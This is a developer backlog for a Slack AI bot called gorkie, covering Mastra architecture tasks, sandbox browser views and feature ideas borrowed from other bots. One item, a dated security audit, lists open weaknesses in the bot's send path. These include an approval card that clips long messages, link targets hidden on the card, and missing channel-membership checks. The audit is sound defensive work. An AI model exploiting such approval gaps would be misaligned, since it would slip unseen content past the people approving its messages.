- [ ] Two parts of the 2026-08-26 architecture review deliberately left alone, decide whether they are worth doing. First, `chat/client.ts` still constructs `SlackAgentAdapter` at import. Socket Mode connects on `initialize()` rather than in the constructor, so this costs an env read and no I/O, and making it lazy means rewriting 39 `slack.` call sites on a live bot for little gain. Second, `chat/instance.ts` still throws rather than holding a test adapter, because with no test suite the second adapter would be hypothetical, and the rule is that one adapter is a hypothetical seam and two is a real one. Both become worth doing the moment a first test exists.

- [ ] Build the per-user profile on `user_settings`, not on Mastra working memory. Schema change, so ask before doing it. The shape that works given the frozen-`resourceId` finding above: a second text column next to `user_settings.instructions`, keyed the same way, read in the orchestrator's `instructions` function through `channelContext(requestContext).userId`, which is the live speaker on every turn rather than the thread owner. Two slots with different owners, both injected: `instructions` stays human-authored and the agent never edits it, the new column is agent-maintained and the human can view, edit or clear it in App Home. Keep it prose, not a Zod schema, precisely because it has to be editable: a template stores a markdown string, so the App Home editor is the existing plain multiline input from `chat/app-home/instructions/`, while a schema stores JSON and would need a field-per-input form or a JSON textarea. The agent's write path should be a tool rather than an OM `Extractor`: an extractor runs over a batch spanning several speakers and has no way to say which one a fact belongs to, whereas a tool call happens inside the current turn where `requestContext` already names the speaker.

## Ideas
- [ ] Add focus mode, kyto-style (`kyto/apps/bot/src/lib/ai/tools/focus.ts` + `lib/ai/focus.ts`). Restrict who gorkie replies to (and even sees) in a thread: focus on one or more user ids and everyone else's messages are hidden from context, so a public thread can't be hijacked; owner always exempt; `clear: true` turns it off. gorkie removed its earlier weaker focus (which only blocked concurrent messages, not prior history) alongside the GitHub-in-threads change. This is the stronger context-filtering version. Needs thread-state to hold the focus set and `chat/history.ts` + the turn context assembly to drop non-focused authors.
- [ ] Embed a live browser/computer view in Slack via Mastra's `BrowserViewer` **Plan refined 2026-09-13 from mastra-agent + coolton.** Key fact: E2B exposes any sandbox port publicly via `sandbox.networking.getPortUrl(port)` / `e2b.getHost(port)`, independent of Slack transport, so an embed does NOT need the webhook migration. mastra-agent's `browser/cdp.ts` does exactly this: `getPortUrl(9222)` on the sandbox, reads `/json/version` for the CloakBrowser CDP WebSocket, and hands it to `@mastra/browser-viewer` (which renders in Mastra Studio, not Slack, so not directly reusable for a Slack embed). Two gorkie-fit paths: (a) cheapest, screenshot on turn end, `agent-browser screenshot` -> `upload_file` -> post inline; zero infra, zero deps, works today. (b) coolton-style live view: run a viewer on a sandbox port (coolton uses Xvfb+x11vnc+noVNC and returns the noVNC page URL; a CDP-screencast page also works), `getHost(port)` gives a public `*.e2b.app` URL, post it in Slack as a link/unfurl since Slack cannot inline a WS stream. (b) needs a template rebuild to include the viewer. Do (a) first.

- [ ] Steal eve's handoff artifacts (`agent/lib/artifacts/`). A subagent saves a long finding as a Markdown document under a reserved `artifacts/` prefix and returns only an id; the parent reads it by id instead of carrying the text through context. gorkie's delegation prompt currently just tells children to "tell it where to put anything bulky", which is a convention rather than a mechanism, and `agent-explore` writes files into a sandbox the parent has to go find. eve bounds the body at 200k chars, closes the artifact kinds to a fixed set so the reader knows what shape it holds, and validates the model-supplied id against an anchored pattern with no dots or slashes so a read cannot traverse out of the prefix.
- [ ] Steal eve's reserved-namespace registry (`agent/lib/blob.ts`). One module lists every reserved storage prefix with the tools that own it, and a single guard refuses any general-purpose write that lands inside one, quoting the owning tool in the refusal. gorkie has the same shape of problem in the sandbox filesystem: nothing stops a model-supplied path from overwriting a skill, a checkout, or another thread's work. The leading-slash normalisation is the detail worth copying, since `/artifacts/x` and `artifacts/x` are the same object.
- [ ] Steal eve's per-agent model split (`agent/lib/models.ts`). It gives the station that writes code the strongest coding model and deliberately runs the reviewer on a different vendor so the review is independent of the model that wrote the code. gorkie routes every agent through the same fallback ladder, so `explore` reviewing `orchestrator`'s work is the same model checking itself.
- [ ] Consider eve's `compaction: { thresholdPercent: 0.75 }` and `limits: { maxOutputTokensPerSession }`. gorkie caps steps (`maxSteps: 1000`) and input tokens, but nothing bounds a session's total output, so a runaway turn is only stopped by the step count.
- [ ] Consider a repo-scoped notes document, eve's factory brain (`agent/lib/factory-brain.ts`): durable curated facts about a repository, capped at 40k chars, keyed by a hash of the repo and loaded at the start of work on it. gorkie's observational memory is thread-scoped, so what it learns about a repository in one thread is unavailable in the next.

- [ ] Decide how a GitHub connection error reaches App Home now. The old MCP path logged and dropped it (`errors[GITHUB_SERVER_NAME]`), and that code is gone; native tool failures surface to the model as tool errors instead, so the Home tab still says "Signed in" while every call fails, and an expired or revoked token never tells the person to reconnect. `mcp_servers.last_error` has no equivalent for GitHub.

- [ ] Skills support: let users add skills from skills.sh, plus custom skills (upload a ZIP, or import from a GitHub gist). Exploratory, not yet scoped.
- [ ] Let channels send rich embeds, starting with the browser. Outbound messages are plain text: `chat/attachments.ts` only covers the inbound direction (downloading a Slack file into the workspace), and every Block Kit builder in the repo sits under `chat/app-home/*/blocks.ts`, which reaches Slack through `publishHome` and so renders the Home tab rather than anything in a conversation. The sandbox already ships `agent-browser`, whose `screenshot <path>` gives a payload for free, so the cheap first version is "here is the page I am looking at" posted inline instead of narrated in prose — which also makes a wrong-page mistake visible to the user immediately rather than three tool calls later. The ambitious version is a live view: `@mastra/browser-viewer` exposes a CDP screencast over a WebSocket, which Slack cannot render inline, so that one needs a hosted viewer URL and an unfurl rather than a true embed. Exploratory, not yet scoped.
- [ ] Adopt `ToolSearchProcessor`'s `includeResolvedTools`. Per-user MCP tools come from the dynamic `tools` function, so today they bypass tool search entirely and sit in the prompt on every turn. Caveat: the flag is all-or-nothing over the resolved set, so `orchestratorTools` would become search-only too.
- [ ] Move wait-schedule cleanup to the schedules `onFinish` hook, removing the sweep loop in `tools/wait.ts` and the delete-before-fire ordering question in the `prepare` hook.
- [ ] Drop `validateCron` from `scheduled-tasks/create.ts`: `Schedules.create` validates the expression itself. Keep the minimum-interval check, which has no native equivalent.
- [ ] Delete `await mastra.startWorkers()` from `index.ts` once confirmed no non-server entry point relies on it; the Mastra server already calls it after `listen`.
- [ ] Replace the `sandboxTools` name Set in `processors/sandbox.ts` with a native tool hook (`hooks.beforeToolCall`), which covers every tool including code mode and extends the sandbox before the tool runs rather than after. Needs a Zod narrowing since the hook context is typed `unknown`.
- [ ] Consider `toModelOutput` for the truncation that `tools/slack/call-api.ts` currently does inside `execute`, which fuses the model-facing preview with the real output.
- [ ] Audited and deliberately kept, do not re-open without new evidence: `tools/search-web.ts` (native `webSearchTool` throws for the `openrouter` provider), `tools/fetch-url.ts` (native `webFetchTool` returns raw HTML, not extracted article text), `MastraStopCondition`, `processors/delegated-tools.ts` (the only thing surfacing sub-agent tool activity), `chat/app-home/` (channels has no App Home API), and `mcp_servers` staying custom (the `mcpClients` storage domain has no field for a bearer token).
- [ ] Local `check:spelling` cannot run: cspell 10 needs Node >=22.18.0 and the container has 22.17.0 with no version manager, while the repo already pins Node 24 (`.nvmrc`, `engines`). CI runs Node 24 so it is unaffected. Get Node 24 into the dev container.
- [ ] Mastra's `WorkspaceSkills` logs through raw `console.warn`/`console.error` instead of the configured logger, so its warnings bypass pino. Worth filing upstream; the local warning goes away once taste-skill is split.

## Product

- [ ] Open from that run: (1) X3 (clone gorkie, `bun install`, `bun run typecheck` in the sandbox) hung on "Retrying typecheck with a bigger node heap" for 15 minutes, the same wedged-sandbox pattern as the prod TTC map turn; the 1 GB sandbox cannot typecheck this repo. (2) X4 uploaded its chart and then its plan message disappeared with no final answer; cause not found, no `could not delete an empty plan` warning in the log. (3) A dev hot reload killed X3 and X4 with no "that turn stopped" notice and left X3's plan stuck in progress (dev drain is 10 s).
- [ ] Send-path security gaps still open (read-only audit, 2026-11-15). Confirmed by reading code: (b) `post_message` to a `user` target does not refuse guests of the same workspace. (c) public channels pass with no requester-membership check and `deliver` auto-joins (`chat/send.ts`); the read side (`assertReadableChannel` in `tools/slack/utils.ts`) also only checks "public", never the requester. Fix: require requester membership for every channel and drop the auto-join. (e) `react` works on any public channel. (f) the approval card clips the message at 300 chars while messages may be 6000, so an unseen tail can go out. (g) `neutralizeBroadcasts` does not cap individual `<@U…>` mentions, and markdown links hide their target on the card. (h) the `send` limit covers approved `post_message` sends only, not follow-up buttons, reacts or canvas edits. (i) `sendFollowUp` in `chat/handlers.ts` posts under the clicker's name with no "Sent by" line or Report button. (j) `assertCanSendTo` passes when `conversations.info` returns no channel. Suspected, needs a live check: Enterprise Grid cross-workspace targets (`is_org_shared` unchecked), pending Slack Connect (`is_pending_ext_shared`), approval requester matching in busy threads.
- [ ] Surface the generated thread title in Slack. Titles already exist: Observational Memory's `observation.threadTitle: true` in `src/mastra/agents/orchestrator.ts` updates the thread title whenever the Observer runs (`generateTitle` was removed 2026-11-30 as a duplicate model call nothing read). It just never leaves Mastra's own thread storage. A Slack thread has no title field of its own, being identified by the parent message timestamp, so surfacing it means either editing the parent message, posting the title as the first reply, or showing it in App Home. Decide which, then wire the stored title through.
- [ ] Issue 35, sandbox parity with kyto and coolton. Their sandboxes compile apps while gorkie's freeze. Compare the two setups rather than guessing, the reporter says theirs works on the same class of task.
- [ ] Issue 35, bring back tool display and live embeds, for example the browser view.
- [ ] Issue 35, scheduled tasks are reported broken. Confirm and fix. Related to the streaming-breaks-on-scheduled-task-tools item in this file. Owner reconfirmed broken 2026-09-13 and wants it fixed. Two known symptoms to reproduce with a dummy task (min interval 30 min, so `every 30 minutes`): (1) `Streaming breaks on scheduled task tools` (separate item in Known issues), and (2) verify a created task actually renders in the App Home Scheduled Tasks section now that its empty state was fixed. A dummy task must be made through the live bot (ask gorkie in Slack), not from a dev shell: creation goes through `context.mastra.schedules.create` on the running instance (`tools/scheduled-tasks/create.ts:53`), and importing the app to script it would open a second Slack Socket Mode connection. Trace a scheduled-task fire end to end: the wake path is `schedules.create({ ifIdle: { behavior: 'wake' }, ifActive: { behavior: 'persist' } })`, so confirm the fire wakes the thread and the tool turn streams without the break.
- [ ] Issue 35, add a fallback file upload path. If Slack upload fails, upload through a temporary worker page. Put it in the skill or, better, the prompt, and add a worker skill.

- [ ] When someone adds gorkie or Gork to a channel, auto-add Legacy Gorkie alongside it, so the two stay in the same places without anyone tracking it by hand. There is already an `onMemberJoinedChannel` listener (`lib/allowed-users.ts` keeps the allowlist live through one, and `chat/events.ts` registers the greeting through another; the handler list is an array so a third coexists fine). The open part is what identity does the inviting: gorkie's own bot token cannot invite another app, so this likely needs the Legacy app to watch for the same event itself, or a user token.
- [ ] Add back a thinking display. Slack now has a compact one, so replicate kyto: edit in place, and open a new thinking block past about 50 entries. Check whether the upstream Mastra issue for this has moved.

- [ ] Convert from Socket Mode to webhook mode. No SDK switch needed, confirmed 2026-09-11: `@chat-adapter/slack` declares `type SlackAdapterMode = "webhook" | "socket"` and webhook is its default, while `chat/client.ts:7` explicitly opts into socket. Mastra already builds the receiving half, one POST route per adapter at `/api/agents/{agentId}/channels/{platform}/webhook` (`@mastra/core/dist/channels/agent-channels.d.ts:195-196`), with a stored init promise so handlers can await readiness on a cold start and a `managesRoutes` escape hatch if we would rather own the route. So the work is: drop `mode` and `appToken`, add `signingSecret` plus `SLACK_SIGNING_SECRET` to `src/env.ts` (which today has only `SLACK_BOT_TOKEN` and `SLACK_APP_TOKEN`), and point Slack's Event Subscriptions and Interactivity at the public URL. Prefer `signingSecret` over the `webhookVerifier` option, whose own types carry a SECURITY note that it bypasses built-in verification. The real cost is needing a public URL at all, which is the thing socket mode was buying us.
- [ ] Add OAuth for MCP servers, and finish the GitHub OAuth flow. Blocked on the webhook item above rather than on each other: both need a public redirect URI, which is the shared prerequisite. Note MCP is access-token only today and that was a deliberate call, so this reverses it.
- [ ] Try `connectGithubScopesForTools` from `@github-tools/sdk/connect` to derive the exact GitHub App permissions our 33 tools need, instead of hand-tuning the App config. It is a pure function over the SDK's internal tool catalog (`connect/scopes.ts:177-185`, no `@vercel/connect` import), but the `/connect` barrel also exports `resolveGithubConnector`, which does need `@vercel/connect`. That is an optional peer dep and is not installed, so test that the subpath resolves before relying on it.
- [ ] Ask for permission before submitting user feedback.
- [ ] Rotate the bot token.
- [ ] Run an agent security scan against gorkie.
- [ ] Add a model router.
- [ ] Automatic topic summaries.
- [ ] Work through the open GitHub issues, compaction and observational memory first (#30, #38).
- [ ] Image generation that does not depend on HCAI.
- [ ] Custom Gorkie emojis based on the logo, covering different moods and tasks.
- [ ] Look into Mastra AgentController plus web integration, and decide whether gorkie web is a thing we want.
- [ ] Gork and HuddleFM integration.

## Rewrite parity

The Mastra rewrite absorbed sandboxes, skills, MCP, Slack support and steering. These are the
pieces that have not come back yet.

- [ ] Custom providers (BYOK): model and provider choice from models.dev, a $1 per day key usage cap, encrypted at rest. HCAI BYOK is not allowed. Open question worth settling before building: whether people would trust us to hold their keys at all, since the liability may not be worth it.

## Guardrails

- [ ] Never do time-consuming work in the guardrails prompt, for example finding the latest message in every channel.

## Legacy backlog

- [ ] Add MCP servers to Pi (the sandbox) as well.
- [ ] Consider making gorkie sandbox-first.
- [ ] Move from TWA's account to Devarsh's account.
- [ ] Run the thermo-nuclear code quality review from `cursor/plugins`.
- [ ] Steering.
